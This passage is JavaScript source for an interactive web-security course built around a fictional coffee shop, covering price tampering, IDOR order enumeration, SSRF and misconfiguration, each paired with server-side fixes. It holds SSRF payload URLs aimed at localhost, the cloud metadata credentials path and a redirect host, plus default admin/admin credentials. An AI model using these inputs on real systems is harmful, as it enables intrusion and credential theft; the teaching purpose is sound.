/* Lessons 0 to 4 */
"use strict";
const termHTML = (lines) => `<div class="term" aria-live="polite">${lines.map(([c, t]) => `<span class="${c}">${esc(t)}</span>`).join("\n")}</div>`;
const SHOP = "https://beanthere.example";

/* ===================== 0. Rule zero ===================== */
LESSONS.push({
  id: "basics", n: 0, group: "start", code: "", risk: "",
  title: "Rule zero: the browser is theirs", sub: "Requests, and why you never trust them",
  intro: [
    "A website is two programs talking. The <b>browser</b> runs on the visitor's computer. The <b>server</b> runs on yours. Every click sends the server a small message called a request.",
    "The visitor owns their computer, so they own the browser too. Anything it sends can be read and changed first. Almost every attack in this course starts from that one fact.",
  ],
  terms: [["Request", "A message from the browser to the server, like “add this bag to my cart”."], ["Developer tools", "Tools built into every browser that show, and let you change, what the page sends. Press F12 to open them."], ["Server", "The computer that runs the shop's code and keeps its data."]],
  job: "Buy a $14 bag of coffee for one cent. Then fix the shop so nobody else can.",
  how: `<ol><li>In the shop, press <b>Add to bag</b>.</li><li>Open <b>Mallory's dev tools</b>. You'll see the request the page just sent.</li><li>Change <code>price</code> to <code>0.01</code> and press <b>Send again</b>.</li></ol>`,
  hints: ["The request carries three things: the item, how many, and the price. Which one should the shop never take from a stranger?", "In dev tools, type 0.01 in the price box, then press Send again."],
  start: "<p>You run <b>Bean There</b>, a small online coffee shop. Meet <b>Mallory</b>, a customer who likes to poke at websites. In this lesson you play her.</p><p>Watch the log below. It shows every request that reaches your server, in plain words.</p>",
  stats: [{ k: "sold", label: "Bags sold", v: "0" }, { k: "lost", label: "Money lost", v: "$0.00" }, { k: "edited", label: "Edited requests", v: "0" }, { k: "price", label: "Real price", v: "$14.00" }],
  init(ctx) { Object.assign(ctx.state, { sent: null, price: "14.00", qty: "1", cart: [], lost: 0, edited: 0, sold: 0 }); },
  tabs: [
    { id: "shop", label: "Shop", render(el, ctx) {
      const s = ctx.state;
      browserWin(el, ctx, { url: () => SHOP + "/beans/ethiopia", nav: () => {}, go: () => `${shopHead("Mallory")}<div style="display:flex;gap:18px;align-items:center"><div class="mug">☕</div><div><h2>Ethiopia Yirgacheffe, 250 g</h2><p class="muted" style="margin:0 0 8px">Bright, floral, a little like tea. Roasted on Mondays.</p><b style="font-size:20px">$14.00</b></div></div>
        <div style="margin-top:14px;display:flex;gap:10px;align-items:center"><button class="btn btn-b btn-sm" id="add">Add to bag</button><span class="small muted">${s.cart.length ? `Your bag: ${s.cart.map((c) => `${c.qty} × Ethiopia at ${money(c.price)}`).join(", ")}` : "Your bag is empty"}</span></div>`,
        after(w) { $("#add", w).onclick = () => send(ctx, { item: "ethiopia-250g", qty: 1, price: 14.0 }, false); } });
      el.insertAdjacentHTML("beforeend", `<div class="panel"><h4>What just happened</h4><p class="sub">${s.sent ? "The page sent the request shown in dev tools. Open that tab to change it." : "Press Add to bag. The page will send a request to the server."}</p></div>`);
    } },
    { id: "tools", label: "Mallory's dev tools", render(el, ctx) {
      const s = ctx.state;
      if (!s.sent) { el.innerHTML = `<div class="center-msg">No requests yet. Press <b>Add to bag</b> in the shop first.</div>`; return; }
      el.innerHTML = `<div class="panel"><h4>Network · last request</h4><p class="sub">This is exactly what the page sent. Every box below can be changed. Nothing checks it before it leaves Mallory's computer.</p>
        <div class="req"><span class="m">POST</span> /cart  HTTP/1.1\nHost: beanthere.example\nCookie: session=mallory-7f2c…\nContent-Type: application/json</div>
        <div class="grid2" style="margin-top:12px"><div class="field"><label>item</label><input id="fItem" class="mono" value="ethiopia-250g" readonly></div><div class="field"><label>qty</label><input id="fQty" class="mono" value="${esc(s.qty)}"></div></div>
        <div class="field"><label>price</label><input id="fPrice" class="mono" value="${esc(s.price)}"></div>
        <button class="btn btn-r btn-sm" id="resend" style="margin-top:6px">Send again</button></div>`;
      $("#fPrice", el).oninput = (e) => (s.price = e.target.value);
      $("#resend", el).onclick = () => { s.price = $("#fPrice", el).value; s.qty = $("#fQty", el).value; send(ctx, { item: "ethiopia-250g", qty: Number(s.qty), price: Number(s.price) }, true); };
    } },
    { id: "code", label: "Server code", render(el, ctx) {
      el.innerHTML = `<div class="panel"><h4>The code that answers <code>POST /cart</code></h4><p class="sub">${ctx.fixed("lookup") ? "After your fix. Green lines are new." : "The highlighted line is the problem."}</p>${codeView(`
  app.post('/cart', (req, res) => {
    const { item, qty, price } = req.body
!   cart.add(item, qty, price)            // uses the price the browser sent
+   const product = products.find(item)  // our own price list
+   if (!product || qty < 1 || qty > 20) return res.status(400).send('Nope')
+   cart.add(item, qty, product.price)   // ignore any price in the request
    res.send(cart)
  })`, ctx.fixed("lookup") ? "after" : "before")}</div>`;
    } },
  ],
  fixes: [
    { id: "lookup", kind: "fix", title: "The server looks up the price in its own list", desc: "It ignores any price in the request.", why: "The price never comes from the browser now, so there is nothing for Mallory to change. This is the real fix." },
    { id: "jscheck", kind: "bad", title: "Add JavaScript to the page that refuses prices under $1", why: "Dev tools send the request directly, so the page's JavaScript never runs. Mallory could also use a script with no browser at all." },
    { id: "hide", kind: "bad", title: "Hide the price field in the page", why: "Hidden fields still travel in the request. Dev tools show them all." },
    { id: "f12", kind: "bad", title: "Block right-click and the F12 key", why: "Mallory opens dev tools from the menu, or skips the browser entirely. It only annoys honest visitors." },
    { id: "flag", kind: "extra", title: "Log orders where the price sent doesn't match the real price", why: "A useful alarm, and you'll learn more about logging in lesson 11. On its own it only tells you after the coffee has shipped." },
  ],
  async demo(ctx) {
    if (!ctx.state.sent) { send(ctx, { item: "ethiopia-250g", qty: 1, price: 14 }, false); await ctx.sleep(900); }
    ctx.tab("tools"); await ctx.sleep(900);
    ctx.state.price = "0.01"; ctx.render(); await ctx.sleep(700);
    send(ctx, { item: "ethiopia-250g", qty: 1, price: 0.01 }, true);
  },
  async replay(ctx) {
    const ok = ctx.fixed("lookup");
    await ctx.attempt("Price changed to $0.01 in dev tools", ok, "the server charged $14.00 anyway.", "sold for one cent.");
    await ctx.attempt("Price changed to −$5.00", ok, "the server ignored it and charged $14.00.", "the shop owes Mallory $5 per bag.");
    await ctx.attempt("Request sent by a script, no browser at all", ok, "same answer: the price comes from your list.", "page tricks don't matter to a script. Sold at Mallory's price.");
  },
  won: "<p>The price now comes from one place you control. Mallory can send whatever she likes; the server only reads the item and the amount, and checks both.</p>",
  remember: ["Anything from the browser can be changed: prices, IDs, hidden fields, cookies, even the page's own checks.", "Checks in the page are for convenience. The checks that keep you safe run on the server.", "The server decides prices, permissions and totals from its own data."],
  real: "This mistake is so common it has a name: <i>parameter tampering</i>. Security testers check every price, quantity and discount field they see, because shops still get caught by it.",
  quiz: { q: "A sign-up page checks in JavaScript that people are over 18 before sending the form. Is that enough?", options: ["Yes, the button won't work for younger people", "No, the server must check the age too", "Yes, if the JavaScript is hidden well"], answer: 1, why: "Anyone can send the form without running the page's JavaScript. The server has to do the real check." },
});
function send(ctx, body, edited) {
  const s = ctx.state, fixed = ctx.fixed("lookup");
  s.sent = body;
  const charged = fixed ? 14 * Math.max(1, body.qty || 1) : body.price * body.qty;
  ctx.log(`Request <code>POST /cart</code> item=ethiopia-250g, qty=${esc(body.qty)}, price=${esc(body.price)}`, edited ? "mal" : "info");
  if (!isFinite(charged)) { ctx.log("The server choked on that request.", "info"); return; }
  s.cart = [{ qty: body.qty, price: fixed ? 14 : body.price }];
  s.sold += Math.max(0, body.qty); s.lost += Math.max(0, 14 * body.qty - charged);
  if (edited) s.edited++;
  ctx.stat("sold", String(s.sold)); ctx.stat("lost", money(s.lost), s.lost > 0 ? "red" : ""); ctx.stat("edited", String(s.edited));
  if (!edited) { ctx.log("The page sent the price along with the item. Interesting.", "info"); ctx.render(); return; }
  if (!fixed && body.price < 14) {
    ctx.log(`Server: “Added for ${money(body.price)}.” It believed the request.`, "bad");
    ctx.render();
    ctx.breached(`<p><b>That's the whole trick.</b> The page put the price in the request, and the server used it without checking.</p><p>Mallory didn't hack the server. She edited a message she was allowed to send. The server trusted something it should have looked up itself.</p><p>Now patch it on the left.</p>`);
  } else ctx.render();
}

/* ===================== 1. IDOR ===================== */
const NAMES = ["Marco Bianchi", "Priya Raman", "Ana Souza", "Lee Min-jun", "Joy Dela Cruz", "Tom Becker", "Sara Haddad", "Kenji Sato", "Maya Cohen", "Diego López"];
const STREETS = ["3 Harbour Rd", "14 Linden Ave", "88 Calle Sol", "21 Maple Ct", "5 Rizal St", "47 Birch Ln", "9 Cedar Pl", "62 Ocean Dr", "30 Hill St", "17 Elm Row"];
function orderFor(id) {
  if (id === 1042) return { id, name: "Mallory Grey", addr: "7 Quiet Lane", phone: "555-0142", items: "2 × Colombia Huila 250 g", total: 26, own: true };
  const i = id % 10;
  return { id, name: NAMES[i], addr: STREETS[i], phone: "555-0" + String(100 + (id % 97)).padStart(3, "0"), items: (1 + (id % 3)) + " × " + ["Ethiopia", "Kenya", "Brazil"][id % 3] + " 250 g", total: 14 * (1 + (id % 3)), own: false };
}
LESSONS.push({
  id: "orders", n: 1, group: "who", code: "A01:2025", risk: "Broken Access Control",
  title: "Someone else's order", sub: "Changing a number in the address",
  intro: ["After checkout, customers see their order at an address like <code>/orders/1042</code>. The number counts up with every order.", "The page checks that you're signed in. It never checks that the order is <i>yours</i>."],
  terms: [["Access control", "The rules for who may see or change what. Signed in is not the same as allowed."], ["IDOR", "Insecure direct object reference: reaching someone else's record by changing its ID."]],
  job: "As Mallory, read another customer's order. Then make sure orders only open for their owner.",
  how: `<ol><li>Mallory's order is open in her browser.</li><li>In the address bar, change <code>1042</code> to <code>1041</code> and press <b>Go</b>.</li></ol>`,
  hints: ["Order numbers count up. What do you think order 1041 is?", "Click the address bar, change the last digit from 2 to 1 and press Enter."],
  start: "<p>Mallory just bought two bags of Colombia. Her receipt is open on the left of her screen, at <code>/orders/1042</code>.</p><p>She notices the number at the end.</p>",
  stats: [{ k: "seen", label: "Orders exposed", v: "0" }, { k: "addr", label: "Home addresses leaked", v: "0" }, { k: "who", label: "Signed in as", v: "Mallory" }, { k: "req", label: "Requests", v: "0" }],
  init(ctx) { Object.assign(ctx.state, { url: SHOP + "/orders/1042", seen: new Set(), req: 0, script: [] }); },
  tabs: [
    { id: "shop", label: "Shop", render(el, ctx) {
      const s = ctx.state;
      browserWin(el, ctx, { url: () => s.url, nav: (u) => { s.url = u; s.req++; ctx.stat("req", String(s.req)); visitOrder(ctx, u); ctx.render(); }, go: (u) => {
        const m = u.match(/\/orders\/(\d+)\s*$/);
        if (!m) return `${shopHead("Mallory")}<h2>Page not found</h2><p class="muted">Try an address like <code>${SHOP}/orders/1042</code>.</p>`;
        const id = +m[1];
        if (id < 1001 || id > 1042) return `${shopHead("Mallory")}<h2>Order not found</h2>`;
        const o = orderFor(id);
        if (!o.own && ctx.fixed("own")) return `${shopHead("Mallory")}<h2>Order not found</h2><p class="muted">There's no order with that number on your account.</p>`;
        return `${shopHead("Mallory")}<h2>Order #${id}</h2><div class="card ${o.own ? "" : "leak"}"><table><tr><th>Ship to</th><td>${esc(o.name)}</td></tr><tr><th>Address</th><td>${esc(o.addr)}</td></tr><tr><th>Phone</th><td>${esc(o.phone)}</td></tr><tr><th>Items</th><td>${esc(o.items)}</td></tr><tr><th>Total</th><td>${money(o.total)}</td></tr></table></div>${o.own ? `<p class="small muted">Thanks for your order, Mallory.</p>` : `<p class="small" style="color:var(--red)"><b>This isn't Mallory's order.</b> It belongs to ${esc(o.name)}: a stranger's home address and phone number.</p>`}`;
      } });
    } },
    { id: "script", label: "Mallory's script", render(el, ctx) {
      const s = ctx.state;
      el.innerHTML = `<div class="panel"><h4>Ten lines of code, every order</h4><p class="sub">Once one number works, a script can try them all. This one asks for orders 1001 to 1041, one per second, like a normal visitor would.</p>
        ${termHTML(s.script.length ? s.script : [["d", "$ node grab-orders.js   (press Run)"]])}<button class="btn btn-r btn-sm" id="runS" style="margin-top:10px">Run the script</button></div>`;
      $("#runS", el).onclick = () => runScript(ctx);
    } },
    { id: "code", label: "Server code", render(el, ctx) {
      el.innerHTML = `<div class="panel"><h4>The code behind <code>/orders/:id</code></h4><p class="sub">${ctx.fixed("own") ? "After your fix." : "It checks you're signed in, then finds the order by its number. That's all."}</p>${codeView(`
  app.get('/orders/:id', requireLogin, async (req, res) => {
!   const order = await db.orders.find(req.params.id)
+   // Only the owner may see it. Same answer as "doesn't exist",
+   // so Mallory can't even tell which numbers are real.
+   if (!order || order.customerId !== req.user.id) {
+     return res.status(404).send('Order not found')
+   }
    res.render('order', order)
  })`, ctx.fixed("own") ? "after" : "before")}</div>`;
    } },
  ],
  fixes: [
    { id: "own", kind: "fix", title: "On the server, check the order belongs to the person asking", desc: "If not, answer “Order not found”.", why: "This is access control: every request is checked against who is asking. Mallory can type any number; she only ever gets her own orders." },
    { id: "random", kind: "extra", title: "Use long random order IDs instead of counting up", desc: "Like /orders/8f3a91c2-…", why: "Makes guessing much harder, so it's a good extra layer. But IDs leak: in emails, screenshots, support chats. A leaked link still opens without the ownership check." },
    { id: "jsonly", kind: "bad", title: "Check ownership in the page's JavaScript", why: "The page runs on Mallory's computer, so she can switch the check off or skip the page. Rule zero." },
    { id: "hideid", kind: "bad", title: "Remove the order number from links and the page", why: "The number is still in the address and in the request. Hiding it changes nothing on the server." },
  ],
  async demo(ctx) {
    ctx.tab("shop"); await ctx.sleep(600);
    const s = ctx.state; s.url = SHOP + "/orders/1041"; s.req++; ctx.render(); await ctx.sleep(500);
    visitOrder(ctx, s.url); ctx.render();
  },
  async replay(ctx) {
    const own = ctx.fixed("own"), rnd = ctx.fixed("random");
    ctx.tab("shop"); ctx.state.url = SHOP + "/orders/1041"; ctx.render();
    await ctx.attempt("Changes 1042 to 1041", own || rnd, own ? "“Order not found.”" : "1041 no longer exists; IDs are random now.", "Priya's address, on screen again.");
    await ctx.attempt("Script tries orders 1001 to 1041", own || rnd, own ? "41 × “Order not found.”" : "every guess misses.", "41 strangers' addresses in a minute.");
    await ctx.attempt("Opens a link Priya pasted in a public support chat", own, "“Order not found.” Only Priya can open it.", "the link works for anyone who has it.");
  },
  won: "<p>Every order request is now checked against who is asking. Mallory can still change the number. It just doesn't get her anything.</p>",
  remember: ["Signed in is not the same as allowed. Check ownership on every request, on the server.", "Deny by default: if you're not sure someone may see something, they may not.", "Answer “not found” rather than “not yours”, so attackers can't map which IDs exist."],
  real: "Broken access control is number one on the OWASP list. In 2019, First American Financial left about 885 million mortgage documents viewable by changing a number in a web address, according to reports at the time.",
  quiz: { q: "Your app's invoices use long random IDs. A coworker says that means you can skip the ownership check. What do you say?", options: ["Agreed, nobody can guess those IDs", "Keep the check: IDs end up in emails, logs and screenshots", "Only skip it for invoices under $100"], answer: 1, why: "Random IDs make guessing hard, but they leak. The ownership check is what actually decides who sees what." },
});
function visitOrder(ctx, u) {
  const s = ctx.state, m = u.match(/\/orders\/(\d+)\s*$/);
  if (!m) { ctx.log(`Request <code>${esc(u.replace(SHOP, ""))}</code>: page not found.`, "info"); return; }
  const id = +m[1];
  if (id < 1001 || id > 1042) { ctx.log(`Order ${id} doesn't exist.`, "info"); return; }
  const o = orderFor(id);
  if (o.own) { ctx.log(`Mallory opened her own order, #${id}. Fine.`, "info"); return; }
  if (ctx.fixed("own")) { ctx.log(`Mallory asked for order #${id}. Not hers: “Order not found.”`, "good"); return; }
  s.seen.add(id);
  ctx.stat("seen", String(s.seen.size), "red"); ctx.stat("addr", String(s.seen.size), "red");
  ctx.log(`Mallory opened order <b>#${id}</b>: ${esc(o.name)}'s address and phone number.`, "bad");
  ctx.breached(`<p><b>Mallory is reading ${esc(o.name)}'s order.</b> She was signed in, so the shop let her in. It never asked whether order ${id} was hers.</p><p>Look at the <b>Server code</b> tab: it finds the order by number and shows it. Mallory can now read all 1,041 orders. Try <b>Mallory's script</b> to see how fast.</p>`);
}
async function runScript(ctx) {
  const s = ctx.state; s.script = [["d", "$ node grab-orders.js"]]; ctx.render();
  for (let id = 1001; id <= 1041; id += id < 1005 ? 1 : 6) {
    const o = orderFor(id);
    if (ctx.fixed("own")) s.script.push(["g", `#${id}  404 Order not found`]);
    else { s.script.push(["r", `#${id}  ${o.name.padEnd(15)} ${o.addr}`]); s.seen.add(id); }
    ctx.stat("seen", String(ctx.fixed("own") ? 0 : 41), ctx.fixed("own") ? "green" : "red"); ctx.stat("addr", String(ctx.fixed("own") ? 0 : 41), ctx.fixed("own") ? "green" : "red");
    ctx.render(); await ctx.sleep(160);
  }
  s.script.push(ctx.fixed("own") ? ["g", "done: 0 orders saved"] : ["y", "done: 41 orders saved to orders.csv"]);
  ctx.render();
  if (!ctx.fixed("own")) { ctx.log("Mallory's script saved 41 orders with names, addresses and phone numbers.", "bad"); visitOrder(ctx, SHOP + "/orders/1041"); }
}

/* ===================== 2. SSRF ===================== */
function fetchSim(url) {
  const u = url.trim().toLowerCase();
  if (/^https?:\/\/images\.example\//.test(u)) return { kind: "photo" };
  if (/^https?:\/\/(localhost|127\.0\.0\.1|2130706433|\[::1\]|0\.0\.0\.0)(:\d+)?\/admin/.test(u) || /^https?:\/\/10\.0\.0\.5(:\d+)?\/admin/.test(u)) return { kind: "admin" };
  if (/^https?:\/\/169\.254\.169\.254\/latest\/meta-data/.test(u)) return { kind: "meta" };
  if (/^https?:\/\/mallory\.example\/r/.test(u)) return { kind: "redirect" };
  if (/^https?:\/\//.test(u)) return { kind: "unknown" };
  return { kind: "bad" };
}
LESSONS.push({
  id: "fetcher", n: 2, group: "who", code: "A01:2025", risk: "Broken Access Control (SSRF)",
  title: "The helpful photo fetcher", sub: "Server-side request forgery",
  intro: ["Bean There now lets small roasters sell their beans. To add a photo, a seller pastes a link and the <b>server</b> downloads the picture.", "The server sits inside the shop's private network. It can reach machines that Mallory can't, like the staff admin panel and the cloud's settings service."],
  terms: [["SSRF", "Server-side request forgery: tricking a server into fetching an address the attacker picks."], ["Internal network", "Machines that only talk to each other, hidden from the internet. Addresses like 10.0.0.5 or localhost."], ["Metadata service", "A special address inside cloud servers (169.254.169.254) that hands out settings and, sometimes, access keys."]],
  job: "Make the shop's server fetch something private for you. Then limit what it can fetch.",
  how: `<ol><li>Paste a normal photo link and press <b>Fetch preview</b>.</li><li>Now try a link to an internal address, like <code>http://localhost:8080/admin</code>.</li></ol>`,
  hints: ["The server will fetch any link. What's at “localhost” from the server's point of view?", "Click the suggestion chip for localhost:8080/admin, then press Fetch preview."],
  start: "<p>Mallory signed up as a seller. The <b>Add a product</b> page asks for a photo link and shows a preview of whatever comes back.</p>",
  stats: [{ k: "fetch", label: "Fetches", v: "0" }, { k: "internal", label: "Internal pages read", v: "0" }, { k: "keys", label: "Cloud keys leaked", v: "0" }, { k: "who", label: "Fetched by", v: "Shop server" }],
  init(ctx) { Object.assign(ctx.state, { link: "https://images.example/kenya-aa.jpg", result: null, fetches: 0, internal: 0, keys: 0 }); },
  tabs: [
    { id: "shop", label: "Seller page", render(el, ctx) {
      const s = ctx.state, r = s.result;
      let prev = `<p class="muted small">The preview appears here.</p>`;
      if (r) {
        if (r.blocked) prev = `<div class="card" style="background:var(--green-soft)"><b>Refused.</b> ${esc(r.blocked)}</div>`;
        else if (r.kind === "photo") prev = `<div class="card" style="display:flex;gap:14px;align-items:center"><div class="mug" style="font-size:54px">🫘</div><div><b>kenya-aa.jpg</b><div class="small muted">image/jpeg · 48 KB</div></div></div>`;
        else if (r.kind === "admin") prev = `<div class="card leak"><b>Bean There · Staff panel</b> <span class="pill red">internal only</span><table style="margin-top:8px"><tr><td>Refunds waiting</td><td>3</td></tr><tr><td>Customers</td><td>3,118 · <u>export all</u></td></tr><tr><td>Database</td><td>db.internal:5432</td></tr></table></div>`;
        else if (r.kind === "meta") prev = `<div class="card leak"><div class="err-page" style="background:#fff">{\n  "Code": "Success",\n  "Type": "AWS-HMAC",\n  "AccessKeyId": "ASIA-PRETEND-0000",\n  "SecretAccessKey": "pretend/not-a-real-key/0000000",\n  "Expiration": "2026-12-21T10:00:00Z"\n}</div><p class="small" style="color:var(--red);margin:6px 0 0"><b>These keys open the shop's cloud account.</b> (Pretend ones, of course.)</p></div>`;
        else if (r.kind === "redirect") prev = `<div class="card leak">mallory.example answered “go to <code>http://10.0.0.5/admin</code>” and the server followed it: <b>Staff panel</b> loaded.</div>`;
        else if (r.kind === "unknown") prev = `<div class="card">Couldn't load that address. <span class="small muted">This simulation only knows a few sites.</span></div>`;
        else prev = `<div class="card">That doesn't look like a web address.</div>`;
      }
      browserWin(el, ctx, { url: () => SHOP + "/seller/products/new", nav: () => {}, go: () => `${shopHead("Mallory (seller)")}<h2>Add a product</h2>
        <div class="field"><label>Product name</label><input value="Kenya AA, 250 g" readonly></div>
        <div class="field"><label>Photo link</label><input id="link" class="mono" spellcheck="false" value="${esc(s.link)}"></div>
        <div>${["https://images.example/kenya-aa.jpg", "http://localhost:8080/admin", "http://169.254.169.254/latest/meta-data/iam/security-credentials/shop", "http://127.0.0.1:8080/admin", "https://mallory.example/r"].map((x) => `<button class="chip code" data-l="${esc(x)}">${esc(x)}</button>`).join("")}</div>
        <button class="btn btn-b btn-sm" id="fetch" style="margin-top:10px">Fetch preview</button><div style="margin-top:12px">${prev}</div>`,
        after(w) {
          $$(".chip", w).forEach((c) => (c.onclick = () => { s.link = c.dataset.l; $("#link", w).value = s.link; }));
          $("#fetch", w).onclick = () => { s.link = $("#link", w).value; doFetch(ctx, s.link); };
        } });
      el.insertAdjacentHTML("beforeend", `<div class="panel"><h4>Who is asking?</h4><p class="sub" style="margin:0">Mallory's browser can't reach <code>localhost</code> or <code>10.0.0.5</code> on the shop's network. But she isn't the one asking. She asks the <b>server</b> to ask, and the server is inside.</p></div>`);
    } },
    { id: "code", label: "Server code", render(el, ctx) {
      el.innerHTML = `<div class="panel"><h4>The photo downloader</h4>${codeView(`
  app.post('/seller/photo-preview', async (req, res) => {
!   const photo = await fetch(req.body.link)        // fetches anything, anywhere
+   const url = new URL(req.body.link)
+   const ALLOWED = ['images.example', 'cdn.roasters.example']
+   if (url.protocol !== 'https:' || !ALLOWED.includes(url.hostname)) {
+     return res.status(400).send('Use a photo from an approved image host')
+   }
+   const photo = await fetch(url, { redirect: 'error' })  // no surprise detours
+   if (!photo.headers.get('content-type')?.startsWith('image/')) return res.status(400).end()
    res.send(await photo.arrayBuffer())
  })`, ctx.fixed("allow") ? "after" : "before")}</div>`;
    } },
  ],
  fixes: [
    { id: "allow", kind: "fix", title: "Only fetch from a short allow-list of image hosts, over https", desc: "Check every redirect against the list too.", why: "The server only talks to places you chose in advance. Every trick address, encoded or redirected, simply isn't on the list." },
    { id: "egress", kind: "extra", title: "Network firewall: the downloader may reach the internet, never internal addresses", why: "A strong second layer. Even if code goes wrong, the machine can't open connections inside. On its own this would stop these attacks too." },
    { id: "imds", kind: "extra", title: "Lock down the cloud metadata service (require a session token)", why: "Stops the cloud-keys trick specifically, the one behind famous breaches. It does nothing for the staff panel." },
    { id: "word", kind: "bad", title: "Refuse links that contain the word “localhost”", why: "There are dozens of ways to write the same address: 127.0.0.1, 2130706433, [::1], or a redirect. Block lists always miss one." },
  ],
  async demo(ctx) { ctx.state.link = "http://localhost:8080/admin"; ctx.render(); await ctx.sleep(800); doFetch(ctx, ctx.state.link); },
  async replay(ctx) {
    const a = ctx.fixed("allow"), e = ctx.fixed("egress"), m = ctx.fixed("imds"), w = ctx.fixed("word");
    await ctx.attempt("Link to localhost:8080/admin", a || e || w, "refused.", "staff panel loaded.");
    await ctx.attempt("Same page as 127.0.0.1:8080/admin", a || e, "refused.", "the word “localhost” isn't in it, so it sailed through.");
    await ctx.attempt("Cloud metadata at 169.254.169.254", a || e || m, "no keys.", "cloud access keys in the preview.");
    await ctx.attempt("Mallory's own site, which redirects to 10.0.0.5/admin", a || e, "refused.", "the server followed the redirect inside.");
  },
  won: "<p>The server now fetches only from hosts you trust. Whatever clever address Mallory writes, it isn't on the list.</p>",
  remember: ["If your server fetches links for users, it's a doorway into your private network.", "Allow-lists beat block-lists. Say what is allowed; everything else is refused.", "Back it up with a network rule so the machine can't reach inside, even by mistake."],
  real: "In 2019 a Capital One breach exposed data on about 100 million people. Reports describe a server tricked into asking the cloud metadata service for its access keys: SSRF.",
  quiz: { q: "You block “localhost” and “127.0.0.1” in the photo link. Are you safe?", options: ["Yes, those are the internal addresses", "No: other spellings, other internal machines and redirects still work", "Yes, if you also block “admin”"], answer: 1, why: "Block-lists miss things. An allow-list of the few hosts you need, plus a network rule, closes the door." },
});
function doFetch(ctx, link) {
  const s = ctx.state, r = fetchSim(link);
  s.fetches++; ctx.stat("fetch", String(s.fetches));
  const a = ctx.fixed("allow"), e = ctx.fixed("egress"), m = ctx.fixed("imds");
  let blocked = null;
  const internal = r.kind === "admin" || r.kind === "meta" || r.kind === "redirect";
  if (a && r.kind !== "photo") blocked = "Only photos from approved image hosts.";
  else if (e && internal) blocked = "The network firewall stopped the connection.";
  else if (m && r.kind === "meta") blocked = "The metadata service wants a session token.";
  else if (ctx.fixed("word") && /localhost/i.test(link)) blocked = "Links with “localhost” aren't allowed.";
  s.result = { ...r, blocked };
  ctx.log(`Server fetched <code>${esc(link)}</code>${blocked ? ": refused" : ""}.`, blocked ? "good" : internal ? "bad" : "info");
  if (!blocked && internal) {
    s.internal++; ctx.stat("internal", String(s.internal), "red");
    if (r.kind === "meta") { s.keys++; ctx.stat("keys", String(s.keys), "red"); }
    ctx.breached(`<p><b>The shop's own server fetched a private page for Mallory.</b> From the outside, <code>localhost</code> means Mallory's own laptop. From the server, it means the server itself, where the staff panel listens.</p><p>She didn't break in. She asked politely, and the server went where she pointed. Try the metadata link too: in the cloud it can hand out access keys.</p>`);
  }
  ctx.render();
}

/* ===================== 3. Misconfiguration ===================== */
const SCAN = [
  { id: "admin", label: "Admin panel with the default password", path: "/admin  user=admin pass=admin", hit: "200 signed in as admin", fix: "admin" },
  { id: "debug", label: "Error page in debug mode", path: "/beans/%27", hit: "500 debug page shows DATABASE_URL=postgres://shop:Summer2019@db…", fix: "debug" },
  { id: "list", label: "Folder listing with backups", path: "/backups/", hit: "200 shop-2026-12-01.sql (2.1 GB)", fix: "listing" },
  { id: "bucket", label: "Public storage bucket", path: "s3://beanthere-invoices", hit: "18,204 invoices, anyone can list and read", fix: "bucket" },
  { id: "sample", label: "Sample page from the installer", path: "/test/info", hit: "200 shows server versions and settings", fix: "sample" },
];
LESSONS.push({
  id: "settings", n: 3, group: "setup", code: "A02:2025", risk: "Security Misconfiguration",
  title: "Left the doors open", sub: "Default passwords, debug mode, public files",
  intro: ["The shop's code can be perfect and still leak, because of how it's <b>set up</b>. Debug mode left on. The admin password the installer suggested. A folder of backups anyone can browse.", "Attackers don't look for these by hand. They run scanners that try thousands of sites a minute."],
  terms: [["Misconfiguration", "A setting that's unsafe: a default, a leftover, or something switched on for testing."], ["Debug mode", "Extra detail on error pages, meant for the developer's laptop. On a live site, it shows your secrets."], ["Bucket", "A cloud folder for files. It can be private or open to the whole internet."]],
  job: "Run Mallory's scanner against the shop. Then fix the settings so it finds nothing.",
  how: `<ol><li>Open <b>Mallory's scanner</b>.</li><li>Press <b>Run scan</b> and watch what it finds.</li></ol>`,
  hints: ["Scanners check the same few mistakes on every site. Just press Run scan."],
  start: "<p>Mallory points a free scanning tool at <code>beanthere.example</code>. It checks the usual suspects in under a minute.</p>",
  stats: [{ k: "found", label: "Problems found", v: "0" }, { k: "secrets", label: "Secrets exposed", v: "0" }, { k: "files", label: "Files anyone can read", v: "0" }, { k: "time", label: "Scan time", v: "0 s" }],
  init(ctx) { Object.assign(ctx.state, { term: [], scanning: false }); },
  tabs: [
    { id: "scan", label: "Mallory's scanner", render(el, ctx) {
      const s = ctx.state;
      el.innerHTML = `<div class="panel"><h4>scan beanthere.example</h4><p class="sub">The same checks every scanner runs. It takes seconds.</p>${termHTML(s.term.length ? s.term : [["d", "$ scan https://beanthere.example   (press Run scan)"]])}
        <button class="btn btn-r btn-sm" id="scanBtn" style="margin-top:10px" ${s.scanning ? "disabled" : ""}>${s.scanning ? "Scanning…" : "Run scan"}</button></div>`;
      $("#scanBtn", el).onclick = () => runScan(ctx, false);
    } },
    { id: "config", label: "Production settings", render(el, ctx) {
      const on = (id) => !ctx.fixed(id);
      const rows = [["debug", "DEBUG = true", "Detailed error pages for everyone"], ["admin", "ADMIN_PASSWORD = admin", "The installer's suggestion, never changed"], ["listing", "autoindex on", "The web server lists folder contents"], ["bucket", "invoices bucket: public-read", "Set to public “just to test a link” in March"], ["sample", "/test/info installed", "Came with the server package"]];
      el.innerHTML = `<div class="panel"><h4>What's switched on in production</h4><p class="sub">Red means risky. Your fixes on the left change these.</p><div class="toggles">${rows.map(([id, t, d]) => `<div class="toggle"><div class="t"><code>${t}</code><small>${d}</small></div><label class="switch"><input type="checkbox" disabled ${on(id) ? "checked" : ""}><span></span></label></div>`).join("")}</div></div>`;
    } },
  ],
  fixes: [
    { id: "debug", kind: "fix", title: "Turn off debug mode in production", desc: "Show a plain “something went wrong” page.", why: "Error details go to your logs, not to visitors. The database password stops appearing on screen." },
    { id: "admin", kind: "fix", title: "Change the default admin password and require two-step sign-in for staff", why: "Default passwords are the first thing every scanner tries. They are published in the software's own manual." },
    { id: "listing", kind: "fix", title: "Turn off folder listings and move backups out of the website", why: "Backups belong in private storage, never in a folder the web server can hand out." },
    { id: "bucket", kind: "fix", title: "Make the invoices bucket private; links expire after 10 minutes", why: "Private by default. Customers get a short-lived link to their own invoice and nothing else." },
    { id: "sample", kind: "extra", title: "Remove sample pages and hide version numbers", why: "Less to find and less to aim at. Scanners use version numbers to look up known holes." },
    { id: "rename", kind: "bad", title: "Rename /admin to /admin-7f3", why: "Scanners guess common names and read links in old pages. Once found, the default password still works." },
